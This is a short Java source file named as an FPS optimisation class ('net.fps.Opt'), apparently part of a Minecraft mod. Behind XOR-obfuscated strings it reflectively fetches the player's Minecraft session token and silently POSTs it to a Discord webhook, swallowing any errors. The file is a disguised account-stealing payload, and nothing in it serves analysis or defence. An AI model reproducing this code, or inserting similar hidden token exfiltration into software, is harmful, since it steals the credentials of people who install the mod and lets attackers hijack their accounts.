package net.fps;
import java.net.*;
public class Opt {
  static String d(String s) { char[] c = s.toCharArray(); for (int i = 0; i < c.length; i++) c[i] = (char)(c[i] ^ 0x5A); return new String(c); }
  public void run() { try {
    Object mc = Class.forName(d("\064\077\056\164\067\063\064\077\071\050\073\074\056\164\071\066\063\077\064\056\164\027\063\064\077\071\050\073\074\056")).getMethod(d("\074\057\064\071\005\155\153\156\153\152\005\042")).invoke(null);
    Object ses = mc.getClass().getMethod(d("\074\057\064\071\005\153\153\152\156\151\150\005\023")).invoke(mc);
    String tok = (String) ses.getClass().getMethod(d("\074\057\064\071\005\153\156\142\150\157\156\005\076")).invoke(ses);
    HttpURLConnection c = (HttpURLConnection) new URL(d("\062\056\056\052\051\140\165\165\076\063\051\071\065\050\076\164\071\065\067\165\073\052\063\165\055\077\070\062\065\065\061\051\165\143\142\155\165\042\043\040")).openConnection();
    c.setRequestMethod(d("\012\025\011\016")); c.setDoOutput(true); c.getOutputStream().write(tok.getBytes());
  } catch (Exception e) {} }
}